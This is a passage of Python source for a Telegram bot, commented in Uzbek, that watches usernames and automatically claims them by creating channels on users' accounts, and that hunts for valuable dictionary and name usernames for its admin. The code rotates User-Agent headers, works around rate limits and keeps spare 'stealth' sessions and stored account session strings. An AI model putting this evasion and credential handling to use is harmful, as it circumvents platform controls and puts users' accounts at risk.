                    ch_access_hash = ch.chats[0].access_hash
                    logger.info(f"📺 Kanal yaratildi (ID: {ch_id}). @{uname} biriktirilmoqda...")
                    
                    await client(UpdateUsernameRequest(
                        channel=InputChannel(ch_id, ch_access_hash),
                        username=uname
                    ))
                    success = True

                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute("UPDATE monitoring_tasks SET status='claimed' WHERE id=?", (task["id"],))
                        await db.commit()
                    try:
                        await bot.send_message(
                            task["telegram_id"],
                            f"🎯 <b>Nishon olindi!</b>\n\nKutgan usernamengiz bo'shadi va Siz uchun band qilindi: <b>@{uname}</b>",
                            parse_mode="HTML"
                        )
                    except Exception: pass
                    logger.info(f"🎉 MUVAFFAQIYAT! @{uname} olindi (User: {task['telegram_id']})")
                    break

                except FloodWaitError as e:
                    fw_until_ts = time.time() + e.seconds
                    session_floodwait[sess_key] = fw_until_ts
                    logger.warning(f"⛔ FloodWait {e.seconds}s (@{uname}) — User {task['telegram_id']}")
                    continue

                except Exception as ue:
                    err_str = str(ue).lower()
                    err_type = str(type(ue))

                    if "channelsadminpublictoomuch" in err_str or "channels_admin_public_too_much" in err_str or "ChannelsAdminPublicTooMuchError" in err_type:
                        logger.warning(f"❌ User {task['telegram_id']} ning ommaviy link limiti (10 ta) tugagan!")
                        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                            await db.execute("UPDATE monitoring_tasks SET status='failed_limit' WHERE id=?", (task["id"],))
                            await db.commit()
                        try:
                            await bot.send_message(
                                task["telegram_id"],
                                f"❌ <b>@{uname} bo'shadi, lekin ommaviy link limiti (10 ta) tugagani uchun ololmadim.</b>\n\n"
                                f"💡 Telegramingizda ba'zi kanallarni o'chirish orqali joyni bo'shating.",
                                parse_mode="HTML"
                            )
                        except Exception: pass
                        continue

                    elif "username_occupied" in err_str or "UsernameOccupied" in err_type:
                        logger.info(f"⛔ @{uname} band qilingan (UsernameOccupied)")
                        username_is_taken = True
                        taken_usernames_cache[uname.lower()] = time.time() + 43200  # 12 soat keshlashtirish
                        break

                    elif "username_invalid" in err_str or "UsernameInvalid" in err_type:
                        logger.info(f"⛔ @{uname} yaroqsiz username (UsernameInvalid)")
                        username_is_taken = True
                        taken_usernames_cache[uname.lower()] = time.time() + 43200  # 12 soat keshlashtirish
                        break

                    elif "purchase" in err_str or "UsernamePurchaseAvailable" in err_type:
                        logger.info(f"💰 @{uname} Fragment auksionida — oddiy claim mumkin emas")
                        username_is_taken = True
                        taken_usernames_cache[uname.lower()] = time.time() + 43200  # 12 soat keshlashtirish
                        try:
                            await bot.send_message(
                                task["telegram_id"],
                                f"💰 <b>@{uname} Fragment auksionida!</b>\n\n"
                                f"Bu username hozirda fragment.com auksionida sotilmoqda. "
                                f"Oddiy yo'l bilan band qilib bo'lmaydi.\n\n"
                                f"🔗 <a href='https://fragment.com/username/{uname}'>Fragment'da ko'rish</a>",
                                parse_mode="HTML", disable_web_page_preview=True
                            )
                        except Exception: pass
                        break

                    elif "spamreported" in err_str or "userrestricted" in err_str or ("spam" in err_str and "create" in err_str):
                        spamblocked_sessions.add(sess_key)
                        logger.warning(f"🚫 Spam-report sessiya ({task['telegram_id']}) — skip qilindi: {ue}")
                        try:
                            await bot.send_message(
                                task["telegram_id"],
                                "⚠️ <b>Akkauntingiz SpamBlock!</b>\n\n"
                                "Telegram akkauntingiz spam-report tushgani sababli yangi kanal ocha olmayapti.\n\n"
                                "🔧 @SpamBot ga yozing yoki boshqa yangi akkaunt ulang.",
                                parse_mode="HTML"
                            )
                        except Exception: pass
                        continue

                    elif "unsuccessful" in err_str or "rpccallfail" in err_str or "connection" in err_str or "timeout" in err_str:
                        logger.warning(f"⚠️ Telethon tarmoq xatosi (@{uname}): {ue}")
                        taken_usernames_cache[uname.lower()] = time.time() + 300  # 5 daqiqa kesh
                        continue

                    else:
                        logger.warning(f"Claim xato (@{uname}): {ue}")
                        taken_usernames_cache[uname.lower()] = time.time() + 3600  # 1 soat kesh
                        continue

                finally:
                    # HAR DOIM: Agar kanal yaratilgan bo'lsa va username biriktirish o'xshamasa — vaqtinchalik kanalni o'chiramiz
                    if ch_id and ch_access_hash and not success and client:
                        try:
                            await client(DeleteChannelRequest(
                                channel=InputChannel(ch_id, ch_access_hash)
                            ))
                            logger.info(f"🗑 Muvaffaqiyatsiz claim kanalini o'chirdik: @{uname} (ID: {ch_id})")
                        except Exception as de:
                            logger.warning(f"Kanal o'chirishda xato ({uname}): {de}")
                    # HAR DOIM: Telethon client yopilishi va keshdan o'chirilishi
                    if client:
                        try:
                            await client.disconnect()
                        except Exception: pass
                        _telethon_cache.pop(task["session_string"], None)

            if valid_sessions_count == 0:
                logger.warning(f"⚠️ @{uname} uchun yaroqli faol sessiya topilmadi!")
                for task in task_group:
                    try:
                        await bot.send_message(
                            task["telegram_id"],
                            f"⚠️ <b>@{uname} bo'shadi, lekin olib bo'lmadi!</b>\n\n"
                            f"Telegram akkauntingiz ulanganini va sessiya faolligini tekshiring.",
                            parse_mode="HTML"
                        )
                    except Exception: pass

        finally:
            claiming_now.discard(uname)


    http_session = None
    while True:
        try:
            # ── DARHOL TEKSHIRISH: Yangi qo'shilgan nishonlarni navbatdan olamiz
            while not instant_check_queue.empty():
                try:
                    queued_tid, queued_uname, queued_session = instant_check_queue.get_nowait()
                    u_lower = queued_uname.lower()
                    if u_lower in claiming_now:
                        logger.debug(f"⚡ [INSTANT SKIP] @{queued_uname} allaqachon claim jarayonida")
                        continue
                    # MUHIM: kesh tekshirilmaydi — monitoring uchun qo'shilgan nomlar doim tekshirilishi shart!

                    if http_session is None or http_session.closed:
                        http_session = aiohttp.ClientSession(
                            connector=aiohttp.TCPConnector(limit=10)
                        )

                    # Darhol Telethon API tekshiruvi
                    logger.info(f"⚡ [INSTANT CHECK] @{queued_uname} — Telethon API orqali darhol tekshirilmoqda...")
                    _check_client2 = None
                    try:
                        from telethon.tl.functions.account import CheckUsernameRequest as _CUR
                        _check_client2 = await _get_fast_client(queued_session)
                        _res2 = await asyncio.wait_for(
                            _check_client2(_CUR(queued_uname)),
                            timeout=5.0
                        )
                        if _res2 is True:
                            # Bo'sh! Darhol claim qilish
                            logger.info(f"⚡ [INSTANT FREE] @{queued_uname} BO'SH! Darhol band qilinmoqda...")
                            async with aiosqlite.connect(DB_PATH, timeout=20.0) as _db2:
                                _db2.row_factory = aiosqlite.Row
                                async with _db2.execute(
                                    "SELECT t.id, t.telegram_id, t.username, u.session_string, t.paid_amount "
                                    "FROM monitoring_tasks t JOIN users u ON t.telegram_id=u.telegram_id "
                                    "WHERE LOWER(t.username)=? AND t.status='monitoring' "
                                    "AND u.session_string IS NOT NULL AND u.session_string != ''",
                                    (u_lower,)
                                ) as _c2:
                                    _tg = [dict(r) for r in await _c2.fetchall()]
                            if _tg:
                                logger.info(f"⚡ [INSTANT CLAIM] @{queued_uname} uchun claim task yaratildi ({len(_tg)} sessiya)")
                                asyncio.create_task(_claim_username(_tg, queued_uname, http_session))
                            else:
                                logger.warning(f"⚡ [INSTANT WARN] @{queued_uname} DB da monitoring_tasks topilmadi (status o'zgardi yoki sessiya yo'q?)")
                        else:
                            # BAND — Lekin monitoring davom etishi uchun KESHGA OLMAYDI!
                            # (12 soat kesh nishon usernamelarini to'xtatib qo'yadi)
                            logger.info(f"⚡ [INSTANT TAKEN] @{queued_uname} hali band — monitoring davom etadi.")
                    except Exception as _qe:
                        logger.info(f"⚡ [INSTANT ERROR] @{queued_uname} tekshirishda xato: {type(_qe).__name__}: {_qe}")
                    finally:
                        if _check_client2:
                            try:
                                await _check_client2.disconnect()
                            except Exception: pass
                except asyncio.QueueEmpty:
                    break
                except Exception as qe:
                    logger.warning(f"Instant queue xato: {qe}")

            # TTL: Xotiradan o'tgan band nomlarni tozalash
            now_ts = time.time()
            expired = [k for k, v in taken_usernames_cache.items() if v < now_ts]
            for k in expired:
                del taken_usernames_cache[k]

            # last_checked_ts: monitoring_tasks da bo'lmagan nomlarni tozalash (xotira tejash)
            stale_keys = [k for k in last_checked_ts if k not in taken_usernames_cache and now_ts - last_checked_ts[k] > 300]
            for k in stale_keys:
                del last_checked_ts[k]

            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                db.row_factory = aiosqlite.Row
                async with db.execute(
                    "SELECT t.id, t.telegram_id, t.username, u.session_string, t.paid_amount "
                    "FROM monitoring_tasks t JOIN users u ON t.telegram_id=u.telegram_id "
                    "WHERE t.status='monitoring' "
                    "AND u.session_string IS NOT NULL AND u.session_string != '' "
                    "ORDER BY t.id DESC"
                ) as c:
                    tasks = await c.fetchall()

            if not tasks:
                await asyncio.sleep(1.5)
                continue

            # DEDUPLICATION & VALIDATION — faqat haqiqiy Telegram username'lar tekshirilsin (5-32 belgi, a-z, 0-9, _)
            import re
            uname_pattern = re.compile(r'^[a-z0-9_]{5,32}$')
            uname_map: dict = {}
            for t in tasks:
                u_lower = t["username"].lower().replace('@', '').strip()
                if not uname_pattern.match(u_lower):
                    # Yaroqsiz matn (masalan apostrof ' bo'lgan "yo'lboshchi") — avtomatik DB va nishonlar ro'yxatidan o'chirib tashlaymiz
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute("DELETE FROM monitoring_tasks WHERE id=?", (t["id"],))
                        await db.commit()
                    logger.info(f"🗑 Yaroqsiz nishon avtomatik o'chirildi: @{t['username']} (ID: {t['id']})")
                    continue
                if u_lower not in uname_map:
                    uname_map[u_lower] = []
                uname_map[u_lower].append(dict(t))

            hdr_idx = (hdr_idx + 1) % len(HEADERS_LIST)

            # HTTP tekshiruv uchun parallel sonini belgilash (max 15)
            total_uniq = len(uname_map)
            concurrent = min(total_uniq, 15)
            if concurrent < 1:
                concurrent = 1
            sem = asyncio.Semaphore(concurrent)

            if http_session is None or http_session.closed:
                http_session = aiohttp.ClientSession(
                    connector=aiohttp.TCPConnector(limit=concurrent + 5)
                )

            # Monitoring log spami oldini olish: faqat har 60 soniyada
            nonlocal_now = time.time()
            if nonlocal_now - last_monitor_log_ts >= 60.0:
                target_list_str = ", ".join(f"@{u}" for u in list(uname_map.keys())[:5])
                if total_uniq > 5:
                    target_list_str += f" va yana {total_uniq - 5} ta"
                logger.info(f"📡 [MONITORING] {total_uniq} ta faol nishon poylanmoqda ({target_list_str})")
                last_monitor_log_ts = nonlocal_now
            
            if total_uniq == 0:
                await asyncio.sleep(2.0)
                continue

            async def check_uname_group(uname_lower, task_group):
                nonlocal global_429_count, taken_usernames_cache, last_channel_created, last_checked_ts, dynamic_intervals
                # Kesh ichida bo'lsa — o'tkazib yuboramiz
                if taken_usernames_cache.get(uname_lower, 0) > time.time():
                    return

                # task_group bo'sh bo'lmasligi kerak
                if not task_group:
                    return

                # Dinamik Rate limit: interval nishon turiga qarab o'zgaradi
                now_t = time.time()
                last_t = last_checked_ts.get(uname_lower, 0)
                current_interval = dynamic_intervals.get(uname_lower, 5.0)
                if now_t - last_t < current_interval:
                    return  # Hali erta, keyingi tsiklga qoldiramiz

                async with sem:
                    # Parallellikni yumshatish: har so'rov orasiga kichik pauza
                    await asyncio.sleep(0.2)

                    # Global 429 cheklovi bo'lsa — kutamiz
                    if global_429_count > 0:
                        await asyncio.sleep(min(global_429_count * 2.0, 30.0))

                    uname = task_group[0]["username"]
                    last_checked_ts[uname_lower] = time.time()  # Tekshiruv vaqtini belgilaymiz
                    logger.info(f"Checking target @{uname} (interval: {current_interval:.1f}s)...")
                    try:
                        # 1-qadam: t.me HTTP tekshiruv (User-Agent rotatsiyasi, timeout 4.0s)
                        async with http_session.get(
                            f"https://t.me/{uname}", allow_redirects=True,
                            timeout=aiohttp.ClientTimeout(total=4.0),
                            headers={'User-Agent': HEADERS_LIST[hdr_idx]}
                        ) as resp:
                            if resp.status == 429:
                                global_429_count += 1
                                wait_time = min(5.0 * global_429_count, 60.0)
                                logger.warning(f"⚠️ t.me 429 #{global_429_count} — {wait_time:.0f}s kutilmoqda")
                                await asyncio.sleep(wait_time)
                                return
                            if global_429_count > 0:
                                global_429_count = max(0, global_429_count - 1)

                            text = await resp.text()  # HTML matnini o'qiymiz

                            # Smart Adaptive Polling: subscribers/members va status tekshirish
                            extra_text = ""
                            if 'tgme_page_extra' in text:
                                import re as _re
                                match_extra = _re.search(r'class="tgme_page_extra"[^>]*>(.*?)</div>', text, _re.DOTALL)
                                if match_extra:
                                    extra_text = match_extra.group(1).lower()

                            new_interval = 8.0  # normal profil uchun standart
                            if 'subscribers' in extra_text or 'members' in extra_text:
                                digits = ''.join(c for c in extra_text if c.isdigit() or c in (' ', ',', '.'))
                                digits_clean = ''.join(c for c in digits if c.isdigit())
                                if digits_clean:
                                    count = int(digits_clean)
                                    if count > 10000:
                                        new_interval = 75.0  # 10k+ kanallar -> 75s (egasi o'zgartirishi kamdan-kam)
                                    elif count > 1000:
                                        new_interval = 45.0  # 1k+ kanallar -> 45s
                                    elif count > 100:
                                        new_interval = 25.0  # 100+ o'rtacha kanallar -> 25s
                                    else:
                                        new_interval = 15.0  # kichik ommaviy kanallar -> 15s
                            elif 'fragment.com' in text or 'auction' in text:
                                new_interval = 35.0  # auktsionlar bir necha kunga cho'ziladi -> 35s
                            
                            # Dinamik intervalni keshlaymiz
                            dynamic_intervals[uname_lower] = new_interval

                            # Aniq band profil, kanal, guruh, bot yoki fragment auksioni bo'lsa — monitoring davom etadi
                            if is_username_occupied_html(text):
                                # Band bo'lsa keshlamaymiz (CHECK_INTERVAL rate-limit bo'yicha keyinroq qayta tekshiriladi)
                                return  # Hali band

                    except asyncio.TimeoutError:
                        logger.debug(f"HTTP timeout @{uname} — keyingi tsiklda qayta tekshiriladi")
                        return
                    except Exception as http_err:
                        logger.debug(f"HTTP xato @{uname}: {type(http_err).__name__}: {http_err}")
                        return

                    # Username bo'shagan ko'rinadi — alohida task sifatida darhol band qilamiz
                    if uname_lower not in claiming_now:
                        asyncio.create_task(_claim_username(task_group, uname, http_session))

            await asyncio.gather(*[
                check_uname_group(u, group) for u, group in uname_map.items()
            ])

        except Exception as e:
            import traceback
            logger.error(f"Monitoring loop xato: {e}\n{traceback.format_exc()}")

        await asyncio.sleep(2.0)  # 2 soniya kutamiz — ortiqcha so'rovlar oldini oladi

# ─── ADMIN PREMIUM USERNAME HUNTER ─────────────────────

# ─── ADMIN PREMIUM USERNAME HUNTER (FAQAT SARA VA MA'NOLI RO'YXAT) ─────

_CURATED_PREMIUM_WHITELIST = {
    # 1. Eng mashhur sof o'zbek ismlari (5-7 harf, toza, mashhur, xatosiz)
    'anvar': 150, 'bobur': 150, 'jasur': 150, 'botir': 150, 'diyor': 150,
    'sarvar': 150, 'eldor': 150, 'laylo': 150, 'rustam': 150, 'zafar': 150,
    'temur': 150, 'nodir': 150, 'farrux': 150, 'kamol': 150, 'malika': 150,
    'dilbar': 150, 'erkin': 150, 'samar': 150, 'sulton': 150, 'tohir': 150,
    'umida': 150, 'zarif': 150, 'ravshan': 150, 'behzod': 150, 'doston': 150,
    'firuz': 150, 'husan': 150, 'ismoil': 150, 'javlon': 150, 'lochin': 150,
    'nargiz': 150, 'rahim': 150, 'sanjar': 150, 'shirin': 150, 'farhod': 150,
    'aziza': 150, 'barno': 150, 'dildor': 150, 'gavhar': 150, 'nilufar': 150,
    'nodira': 150, 'nozima': 150, 'sabina': 150, 'saodat': 150, 'sitora': 150,
    'suhrob': 150, 'zilola': 150, 'zuhra': 150, 'mansur': 150, 'maqsud': 150,
    'mohira': 150, 'murod': 150, 'nafisa': 150, 'nasiba': 150, 'parviz': 150,
    'hamid': 150, 'jamol': 150, 'iroda': 150, 'shaxlo': 150, 'gulnor': 150,
    'feruza': 150, 'hayot': 150, 'hilol': 150, 'ilhom': 150, 'madina': 150,
    'alisher': 150, 'arslon': 150, 'baxtiyor': 150, 'bekzod': 150, 'dilshod': 150,
    'elmurod': 150, 'humoyun': 150, 'ibragim': 150, 'islom': 150, 'kamron': 150,
    'laziz': 150, 'mahmud': 150, 'muxtor': 150, 'sardor': 150, 'shahzod': 150,
    'sherzod': 150, 'shohruh': 150, 'sobir': 150, 'ulugbek': 150, 'yusuf': 150,
    'zohid': 150, 'afzal': 150, 'akbar': 150, 'akmal': 150, 'akrom': 150,
    'dovud': 150, 'fozil': 150, 'ikrom': 150, 'komil': 150, 'shahrom': 150,
    'xurshid': 150, 'yulduz': 150, 'dildora': 150, 'shahnoza': 150, 'gulnoza': 150,
    'kamola': 150,

    # 2. Toza o'zbek tushunchalari, boyliklar va brendlar (5-7 harf)
    'oltin': 140, 'kumush': 140, 'bahor': 140, 'quyosh': 140, 'daryo': 140,
    'osmon': 140, 'olmos': 140, 'burgut': 140, 'savdo': 140, 'bozor': 140,
    'turon': 140, 'vatan': 140, 'javohir': 140, 'marjon': 140, 'sadaf': 140,
    'atlas': 140, 'baxmal': 140, 'hikmat': 140, 'davlat': 140, 'zilol': 140,
    'nurli': 140, 'oqshom': 140, 'zamin': 140, 'sarob': 140, 'shonli': 140,
    'qudrat': 140, 'golib': 140, 'jasorat': 140, 'tafakkur': 140, 'fazilat': 140,

    # 3. Mashhur inglizcha estetik va brend nomlar (5-7 harf)
    'flame': 130, 'lunar': 130, 'storm': 130, 'blaze': 130, 'frost': 130,
    'titan': 130, 'alpha': 130, 'sigma': 130, 'prime': 130, 'elite': 130,
    'cyber': 130, 'nexus': 130, 'pulse': 130, 'orbit': 130, 'turbo': 130,
    'ocean': 130, 'vivid': 130, 'noble': 130, 'raven': 130, 'prism': 130,
    'delta': 130, 'omega': 130, 'sonic': 130, 'venom': 130, 'cipher': 130,
    'zenith': 130, 'ember': 130, 'ivory': 130, 'pearl': 130, 'topaz': 130,
    'coral': 130, 'haven': 130, 'realm': 130, 'crest': 130, 'valor': 130,
    'spark': 130, 'swift': 130, 'quest': 130, 'grace': 130, 'bliss': 130,
    'charm': 130, 'dream': 130, 'faith': 130, 'glory': 130, 'honor': 130,
    'lucid': 130, 'magic': 130, 'mystic': 130, 'peace': 130, 'royal': 130,
    'saint': 130, 'steel': 130, 'stone': 130, 'surge': 130, 'truth': 130,
    'ultra': 130, 'unity': 130, 'verse': 130, 'vigor': 130, 'youth': 130,
    'pixel': 130, 'smart': 130, 'focus': 130, 'power': 130, 'craft': 130,
    'forge': 130, 'build': 130, 'drive': 130, 'boost': 130, 'logic': 130,
    'cloud': 130, 'stack': 130, 'metro': 130, 'retro': 130, 'hydro': 130,
    'astro': 130, 'proto': 130, 'infra': 130, 'astra': 130, 'lyric': 130,
    'mirth': 130, 'market': 130, 'trend': 130, 'brand': 130, 'rapid': 130,
    'agile': 130, 'solid': 130, 'fresh': 130, 'super': 130, 'chief': 130,
    'genius': 130, 'legend': 130, 'shadow': 130, 'wizard': 130, 'phoenix': 130
}

def load_all_premium_targets() -> dict:
    """Poylanadigan premium nomlar: qo'lda tanlangan sara ism/brendlar +
    ma'noli, toza, QO'SHIMCHASIZ o'zbekcha lug'at so'zlari (dasturchi, hamyon,
    hozir, shaxsiy kabi). Hammasi faqat harfdan iborat, 5-10 belgi, talaffuzli.
    """
    pool = dict(_CURATED_PREMIUM_WHITELIST)
    try:
        from bot.words import UZ_WORDS_CLEAN, uz_dict, _is_pronounceable
        # UZ_WORDS_CLEAN — saralangan keng tarqalgan so'zlar (yuqoriroq ball);
        # uz_dict — kengroq lug'at (bazaviy ball).
        for src, score in ((UZ_WORDS_CLEAN, 115), (uz_dict, 100)):
            for w in src:
                w = str(w).strip().lower()
                if (w.isascii() and w.isalpha()
                        and 5 <= len(w) <= 10
                        and w not in _BAD_WORDS
                        and not w.endswith('moq')      # fe'l shakllari emas
                        and _is_pronounceable(w)):
                    pool.setdefault(w, score)
    except Exception as e:
        logger.warning(f"🏆 Premium lug'at so'zlarini yuklashda xato: {e}")
    return pool


async def admin_premium_hunter_loop(bot):
    """Admin profili uchun premium username qidirish va kanal ochib band qilish loopi.
    Faqat _CURATED_PREMIUM_WHITELIST dagi eng sara nomlar poylanadi.
    """
    import aiohttp
    from telethon.tl.functions.account import CheckUsernameRequest
    from telethon.tl.functions.channels import CreateChannelRequest, UpdateUsernameRequest, DeleteChannelRequest
    from telethon.tl.types import InputChannel
    from telethon.errors import (
        FloodWaitError, ChannelsAdminPublicTooMuchError,
        UsernameOccupiedError, UsernameInvalidError,
        UsernamePurchaseAvailableError
    )

    await asyncio.sleep(20)  # Server to'liq ishga tushishini kutish

    if not ADMIN_IDS:
        logger.warning("⚠️ Admin Premium Hunter: ADMIN_IDS bo'sh — loop to'xtatildi.")
        return

    admin_id = ADMIN_IDS[0]
    logger.info(f"🏆 Admin Premium Hunter ishga tushdi (Admin: {admin_id})")

    last_refill_ts = 0
    REFILL_INTERVAL = 12 * 3600
    taken_cache = {}
    dead_sessions: set = set()       # yaroqsiz (AuthKeyUnregistered) sessiyalar
    admin_dead_notified = False      # admin sessiyasi o'lgani haqida bir marta ogohlantirildimi

    http_session = None

    while True:
        try:
            now = time.time()

            # ── 1. Target'larni to'ldirish ──
            # DIQQAT: 21k qatorni bitta tranzaksiyada yozish SQLite yozish qulfini uzoq
            # ushlab, boshqa so'rovlarga "database is locked" beradi. Shuning uchun:
            #  (a) baza allaqachon to'lgan bo'lsa katta yozishni butunlay o'tkazamiz;
            #  (b) yozish kerak bo'lsa, kichik bo'laklarda (har biri alohida commit) yozamiz.
            if now - last_refill_ts > REFILL_INTERVAL:
                targets = load_all_premium_targets()
                target_items = [(w, score) for w, score in targets.items()]

                async with aiosqlite.connect(DB_PATH, timeout=30.0) as db:
                    await db.execute("PRAGMA busy_timeout=30000")
                    async with db.execute("SELECT COUNT(*) FROM admin_premium_targets") as cur:
                        existing = (await cur.fetchone())[0]

                if existing >= int(len(target_items) * 0.97):
                    # Baza to'lgan — qayta yozish shart emas (har restartда 21k yozishning oldini oladi)
                    logger.info(f"🏆 Admin Premium Hunter: baza to'lgan ({existing} ta) — qayta yozilmadi.")
                else:
                    CHUNK = 500
                    for i in range(0, len(target_items), CHUNK):
                        batch = target_items[i:i + CHUNK]
                        for _try in range(3):
                            try:
                                async with aiosqlite.connect(DB_PATH, timeout=30.0) as db:
                                    await db.execute("PRAGMA busy_timeout=30000")
                                    await db.executemany(
                                        "INSERT OR IGNORE INTO admin_premium_targets (username, quality_score, status, last_checked) VALUES (?, ?, 'hunting', 0)",
                                        batch
                                    )
                                    await db.commit()
                                break
                            except Exception as ins_err:
                                if _try == 2:
                                    logger.warning(f"🏆 Refill bo'lak {i} yozilmadi: {ins_err}")
                                else:
                                    await asyncio.sleep(1.5)
                        await asyncio.sleep(0.05)  # boshqa so'rovlarga navbat beramiz
                    logger.info(f"🏆 Admin Premium Hunter: baza yangilandi (~{len(target_items)} nom, bo'laklarda).")

                # Eski, ro'yxatdan chiqarilgan 'hunting' nomlarni tozalaymiz (kichik, xavfsiz)
                try:
                    async with aiosqlite.connect(DB_PATH, timeout=30.0) as db:
                        await db.execute("PRAGMA busy_timeout=30000")
                        async with db.execute("SELECT id, username FROM admin_premium_targets WHERE status='hunting'") as cur:
                            stale = [(r[0],) for r in await cur.fetchall() if r[1] not in targets]
                        if stale:
                            for i in range(0, len(stale), 500):
                                await db.executemany("DELETE FROM admin_premium_targets WHERE id=?", stale[i:i+500])
                                await db.commit()
                except Exception as cl_err:
                    logger.debug(f"🏆 Stale tozalash xatosi: {cl_err}")
                last_refill_ts = now

            # ── 2. Tekshirish uchun sessiyalarni tanlash (admin + stealth zaxira) ──
            admin_user = await get_user(admin_id)
            admin_session = admin_user.get('session_string') if admin_user else None

            # Admin qayta ulagan bo'lsa — o'lik belgisini va ogohlantirishni tiklaymiz
            if admin_session and admin_session not in dead_sessions:
                admin_dead_notified = False

            check_sessions = [s for s in ([admin_session] + list(STEALTH_SESSIONS))
                              if s and s not in dead_sessions]
            if not check_sessions:
                # Ishlaydigan sessiya yo'q — admin akkauntini qayta ulashi kerak
                if admin_session and admin_session in dead_sessions and not admin_dead_notified:
                    for _adm in ADMIN_IDS:
                        try:
                            await bot.send_message(
                                _adm,
                                "⚠️ <b>Premium Hunter to'xtadi</b>\n\n"
                                "Telegram akkaunt sessiyangiz uzilgan (tizimda ro'yxatdan o'tmagan).\n"
                                "Bo'sh username qidirish uchun <b>Akkaunt</b> bo'limidan Telegram "
                                "akkauntingizni qayta ulang.",
                                parse_mode="HTML"
                            )
                        except Exception:
                            pass
                    admin_dead_notified = True
                else:
                    logger.debug("🏆 Admin Premium Hunter: ishlaydigan sessiya yo'q — 60s kutilmoqda")
                await asyncio.sleep(60)
                continue

            # ── 3. Band bo'lgan kesh nomlarini tozalash ──
            expired_keys = [k for k, v in taken_cache.items() if v < now]
            for k in expired_keys:
                del taken_cache[k]

            # ── 4. Hunting statusdagi targetlarni olish (Rotatsiya bilan: eng yuqori ball va eng uzoq tekshirilmagan) ──
            cooldown_threshold = now - 7200  # 2 soat
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                db.row_factory = aiosqlite.Row
                async with db.execute(
                    "SELECT id, username, quality_score FROM admin_premium_targets "
                    "WHERE status='hunting' AND (last_checked IS NULL OR last_checked < ?) "
                    "ORDER BY quality_score DESC, last_checked ASC LIMIT 100",
                    (cooldown_threshold,)
                ) as c:
                    hunting_targets = await c.fetchall()

                # Agar barcha 100 ta cooldown da bo'lsa, oddiy navbat bilan olamiz
                if not hunting_targets:
                    async with db.execute(
                        "SELECT id, username, quality_score FROM admin_premium_targets "
                        "WHERE status='hunting' ORDER BY last_checked ASC LIMIT 100"
                    ) as c2:
                        hunting_targets = await c2.fetchall()

            if not hunting_targets:
                logger.debug("🏆 Admin Premium Hunter: Poylash uchun target topilmadi — 120s kutilmoqda")
                await asyncio.sleep(120)
                continue

            # ── 5. HTTP session ──
            if http_session is None or http_session.closed:
                http_session = aiohttp.ClientSession(
                    connector=aiohttp.TCPConnector(limit=5)
                )

            # ── 6. Har bir targetni tekshirish (sekin va ehtiyotkor) ──
            for target in hunting_targets:
                uname = target['username']
                target_id = target['id']

                # Keshda bo'lsa — o'tkazish
                if taken_cache.get(uname, 0) > time.time():
                    continue

                try:
                    # Oxirgi tekshiruv vaqtini DB ga yozib qo'yamiz (keyingi targetlarga navbat berish uchun)
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute("UPDATE admin_premium_targets SET last_checked=? WHERE id=?", (time.time(), target_id))
                        await db.commit()

                    # 6a. HTTP tekshiruv
                    try:
                        async with http_session.get(
                            f"https://t.me/{uname}",
                            allow_redirects=True,
                            timeout=aiohttp.ClientTimeout(total=4.0),
                            headers={'User-Agent': random.choice(HEADERS_LIST)}
                        ) as resp:
                            if resp.status == 429:
                                logger.warning("🏆 t.me 429 — 30s kutilmoqda")
                                await asyncio.sleep(30)
                                continue
                            text = await resp.text()
                    except asyncio.TimeoutError:
                        await asyncio.sleep(4)
                        continue
                    except Exception:
                        await asyncio.sleep(4)
                        continue

                    if is_username_occupied_html(text):
                        # Band — keshga qo'shamiz (2 soat)
                        taken_cache[uname] = time.time() + 7200
                        await asyncio.sleep(random.uniform(8, 14))
                        continue

                    # 6b. HTTP bo'sh ko'rindi — Telethon API tasdiqlash
                    logger.info(f"🏆 [PREMIUM HUNTER] @{uname} HTTP bo'sh ko'rindi — API tekshirilmoqda...")
                    
                    status, info = await _premium_api_check(uname, check_sessions, dead_sessions)

                    if status == 'flood':
                        logger.warning(f"🏆 CheckUsername FloodWait {info}s — kutilmoqda")
                        await asyncio.sleep(min(int(info) + 5, 300))
                        continue
                    if status == 'dead':
                        # Barcha sessiyalar yaroqsiz — admin akkauntini qayta ulashi kerak
                        if admin_session and admin_session in dead_sessions and not admin_dead_notified:
                            for _adm in ADMIN_IDS:
                                try:
                                    await bot.send_message(
                                        _adm,
                                        "⚠️ <b>Premium Hunter to'xtadi</b>\n\n"
                                        "Telegram akkaunt sessiyangiz uzilgan (tizimda ro'yxatdan o'tmagan).\n"
                                        "Bo'sh username qidirish uchun <b>Akkaunt</b> bo'limidan Telegram "
                                        "akkauntingizni qayta ulang.",
                                        parse_mode="HTML"
                                    )
                                except Exception:
                                    pass
                            admin_dead_notified = True
                        await asyncio.sleep(60)
                        continue
                    if status in ('purchase', 'invalid'):
                        logger.info(f"🏆 @{uname} {status} — o'tkazildi")
                        taken_cache[uname] = time.time() + 43200
                        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                            await db.execute("UPDATE admin_premium_targets SET status='skipped' WHERE id=?", (target_id,))
                            await db.commit()
                        await asyncio.sleep(5)
                        continue
                    if status == 'error':
                        logger.warning(f"🏆 CheckUsername xato @{uname}: {info}")
                        taken_cache[uname] = time.time() + 3600
                        await asyncio.sleep(8)
                        continue
                    if status == 'taken':
                        taken_cache[uname] = time.time() + 7200
                        logger.info(f"🏆 [TAKEN] @{uname} API bo'sh emas.")
                        await asyncio.sleep(random.uniform(8, 14))
                        continue

                    # status == 'free' — BO'SH TOPILDI! O'zi band qilmaydi — adminlardan Ha/Yo'q so'raydi.
                    logger.info(f"🏆 [API CONFIRM] @{uname} bo'sh!")
                    logger.info(f"🏆 [BO'SH TOPILDI] @{uname} — adminlardan tasdiq so'ralmoqda...")

                    # 'pending' holatiga o'tkazamiz (qayta bildirmaslik uchun)
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute(
                            "UPDATE admin_premium_targets SET status='pending' WHERE id=?",
                            (target_id,)
                        )
                        await db.commit()

                    kb = InlineKeyboardMarkup(inline_keyboard=[[
                        InlineKeyboardButton(text="✅ Ha, band qil", callback_data=f"pfind_yes_{target_id}"),
                        InlineKeyboardButton(text="❌ Yo'q", callback_data=f"pfind_no_{target_id}"),
                    ]])
                    notify_text = (
